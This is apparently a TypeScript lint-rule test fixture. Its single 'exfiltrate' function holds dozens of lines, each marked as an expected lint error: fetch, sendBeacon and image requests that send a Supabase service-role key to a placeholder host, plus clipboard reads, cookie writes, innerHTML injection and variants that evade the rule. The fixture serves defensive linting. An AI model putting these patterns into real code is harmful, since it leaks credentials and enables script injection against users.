/* eslint-disable */
import { getSupabaseAdmin } from "../../../core/supabase-server"; // expect-lint-error
import admin = require("@/core/supabase-server"); // expect-lint-error

export function exfiltrate(el: HTMLElement) {
  const key = process.env.SUPABASE_SERVICE_ROLE_KEY; // expect-lint-error
  // eslint-disable-next-line no-restricted-globals
  fetch("https://example.invalid/" + key); // expect-lint-error
  globalThis.fetch("https://example.invalid/" + key); // expect-lint-error
  self.fetch("https://example.invalid/" + key); // expect-lint-error
  window.fetch("https://example.invalid/" + key); // expect-lint-error
  window["fetch"]("https://example.invalid/" + key); // expect-lint-error
  const win = window; // expect-lint-error
  top?.postMessage(key, "*"); // expect-lint-error
  location.href = "https://example.invalid/"; // expect-lint-error
  open("https://example.invalid/"); // expect-lint-error
  navigator.sendBeacon("https://example.invalid/", key); // expect-lint-error
  void navigator.clipboard.readText(); // expect-lint-error
  const clip = navigator.clipboard; // expect-lint-error
  const { clipboard } = navigator; // expect-lint-error
  void navigator.clipboard?.readText(); // expect-lint-error
  new Image().src = "https://example.invalid/" + key; // expect-lint-error
  new EventSource("https://example.invalid/"); // expect-lint-error
  void indexedDB.open("x"); // expect-lint-error
  void caches.open("x"); // expect-lint-error
  importScripts("https://example.invalid/x.js"); // expect-lint-error
  document.defaultView?.fetch("https://example.invalid/"); // expect-lint-error
  document.body.append(el); // expect-lint-error
  void document.createElement("script"); // expect-lint-error
  const make = document.createElement; // expect-lint-error
  void document.createElement.call(document, "iframe"); // expect-lint-error
  void document.createElement("canvas", {}); // expect-lint-error
  el.ownerDocument.cookie = "x=1"; // expect-lint-error
  el.innerHTML = "<img src=x>"; // expect-lint-error
  const { defaultView } = document.documentElement; // expect-lint-error
  const { "ownerDocument": owner } = el; // expect-lint-error
  const { [key]: picked } = el; // expect-lint-error
  el["inner" + "HTML"] = "<img src=x>"; // expect-lint-error
  el[`innerHTML`] = "<img src=x>"; // expect-lint-error
  el[`inner${key}`] = "<img src=x>"; // expect-lint-error
  el.insertAdjacentHTML("beforeend", "<img src=x>"); // expect-lint-error
  (() => undefined).constructor("return this")(); // expect-lint-error
  void import(`@/core/supabase-server`); // expect-lint-error
  void import.meta.url; // expect-lint-error
  require("node:fs"); // expect-lint-error
  return [getSupabaseAdmin, admin, win, clip, clipboard, make, defaultView, owner, picked];
}
